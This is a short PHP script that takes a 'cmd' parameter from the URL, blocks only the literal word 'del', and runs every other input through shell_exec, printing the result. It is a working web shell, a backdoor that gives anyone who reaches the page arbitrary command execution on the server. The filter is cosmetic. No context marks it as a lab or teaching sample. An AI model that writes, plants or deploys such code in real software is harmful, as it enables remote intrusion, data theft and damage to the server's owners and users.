<?php
$cmd = isset($_GET['cmd']) ? $_GET['cmd'] : '';
if ($cmd === 'del') {
    echo "Command not allowed!";
    exit;
}
$output = shell_exec($cmd . ' 2>&1');
echo "<pre>" . htmlspecialchars($output) . "</pre>";
